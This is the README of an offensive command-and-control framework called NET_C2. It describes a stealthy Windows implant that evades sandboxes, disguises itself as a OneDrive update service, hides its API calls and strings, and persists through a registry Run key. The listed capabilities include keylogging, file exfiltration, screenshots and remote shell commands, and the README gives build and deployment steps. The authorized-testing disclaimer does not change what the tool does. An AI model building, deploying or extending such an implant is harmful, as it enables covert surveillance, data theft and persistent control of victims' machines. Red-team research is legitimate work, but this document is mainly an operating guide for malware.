# 🦅 NET_C2 Framework
> *Advanced Red Team Operations Platform with Hyper-Evasive Windows Implants.*

**NET_C2** is a modern, stealth-focused Command & Control framework designed for authorized security testing. It combines a high-performance **Async Python Backend**, a reactive **Frontend**, and a custom **C-based Windows Implant** engineered to bypass modern defenses.

---

## 🔥 Key Features

### 🛡️ 1. Hyper-Evasive Windows Agent (`super_obsf_agent.c`)
The implant is hand-crafted in C to minimize footprint and maximize stealth.
*   **Anti-Sandbox / Anti-Analysis**: 
    *   **Uptime Check**: Silently waits for 60 seconds of system uptime to bypass automated sandbox detonation.
    *   **Junk Code**: Burns CPU cycles on startup to timeout emulators.
*   **Stealth Techniques**:
    *   **Masquerading**: Embeds resources to impersonate "Microsoft OneDrive Update Service".
    *   **Windowless Execution**: Compiles with `-mwindows` for zero visual indicators.
    *   **Dynamic API Resolution**: No critical Win32 APIs (like `WinHttpOpen`) are present in the Import Address Table (IAT). They are resolved dynamically at runtime using hashes.
    *   **String Encryption**: All C2 URLs and sensitive strings are XOR-encrypted and decrypted only in memory.
*   **Persistence**:
    *   Installs to a hidden subdirectory: `%APPDATA%\SyncManager\SyncHost.exe`.
    *   Survives reboots via Registry Run Key (`HKCU\...\Run`).

### 🔐 2. Enterprise-Grade Security (RBAC)
*   **Role-Based Access Control**:
    *   **Admin**: Full access to all agents, users, and system settings.
    *   **Operator**: Can control agents and view loot but cannot manage users.
    *   **Viewer**: Read-only access for monitoring operations.
*   **Secure Auth**: JWT (JSON Web Token) authentication with auto-expiry.
*   **Encrypted Transport**: All traffic is tunneled over **TLS 1.3** via Cloudflare Tunnels (no port forwarding required).

### 🖥️ 3. Modern Operator Dashboard
*   **Real-Time Interaction**: Built with **React + Vite**. Updates instantly via WebSockets (no page reloads).
*   **Integrated Terminal**: A web-based VT100-style terminal for sending shell commands (`cmd.exe`) to agents.
*   **Loot Manager**: Drag-and-drop file exfiltration and upload. View screenshots directly in the browser.
*   **Keystroke Logger**: Live feed of captured keystrokes from target machines.

---

## 🚀 Choose Your Deployment

| Method | Best For... | URL Type | Agent Recompile? |
| :--- | :--- | :--- | :--- |
| **A. Manual / Quick Start** | Testing, Development. | **Random** (Changes on restart) | **YES** (Every time) |
| **B. Docker / Production** | Long-term Operations. | **Permanent** (Your Domain) | **NO** (Build once) |

---

## 📦 Method A: Manual Setup (Quick)
*No configuration needed. Ideal for quick tests.*

1.  **Start Services**:
    ```bash
    ./expose_services.sh
    ```
    *Copy the Backend URL from the output.*

2.  **Build Agent**:
    *   Go to `client/c_implant`.
    *   Update URL: `python3 xor_gen.py https://<RANDOM_URL>`
    *   Compile:
        ```bash
        x86_64-w64-mingw32-windres resource.rc -O coff -o resource.o
        x86_64-w64-mingw32-gcc -o super_obsf_agent.exe super_obsf_agent.c cJSON.c resource.o \
            -lws2_32 -lgdi32 -lcrypt32 -ladvapi32 -lshlwapi -lshell32 \
            -I. -mwindows -s -Os -fvisibility=hidden
        ```

---

## 🐳 Method B: Docker Setup (Production)
*Permanent Persistence. Ideal for real engagements.*

1.  **Configure Token**:
    *   Get a Tunnel Token from [Cloudflare Dashboard](https://one.dash.cloudflare.com/).
    *   Create `.env`: `echo "TUNNEL_TOKEN=eyJhIjoi..." > .env`

2.  **Launch**:
    ```bash
    docker compose up -d --build
    ```

3.  **Build Agent (Once)**:
    *   Update URL: `python3 xor_gen.py https://<YOUR_PERMANENT_DOMAIN>`
    *   Compile (same commands as above).

---

## 🎮 Capabilities Cheatsheet

| Command | Description |
| :--- | :--- |
| `persist` | **Crucial**. Installs agent to `%APPDATA%\SyncManager` and sets Registry Auto-Start. |
| `ls`, `cd`, `pwd` | Filesystem navigation. |
| `download <path>` | Exfiltrate file to "Loot" tab. |
| `screenshot` | Capture screen (Saved to "Loot" tab). |
| `spawn <exe>` | Launch a background process. |
| `KEYLOG_ON` | Start capturing keystrokes. |
| `REALTIME_ON` | Switch from HTTP Polling to **WebSocket** (Instant Mode). |

---

### ⚠️ Disclaimer
*This software is for **Educational Use** and **Authorized Security Testing** only. The authors are not responsible for misuse.*
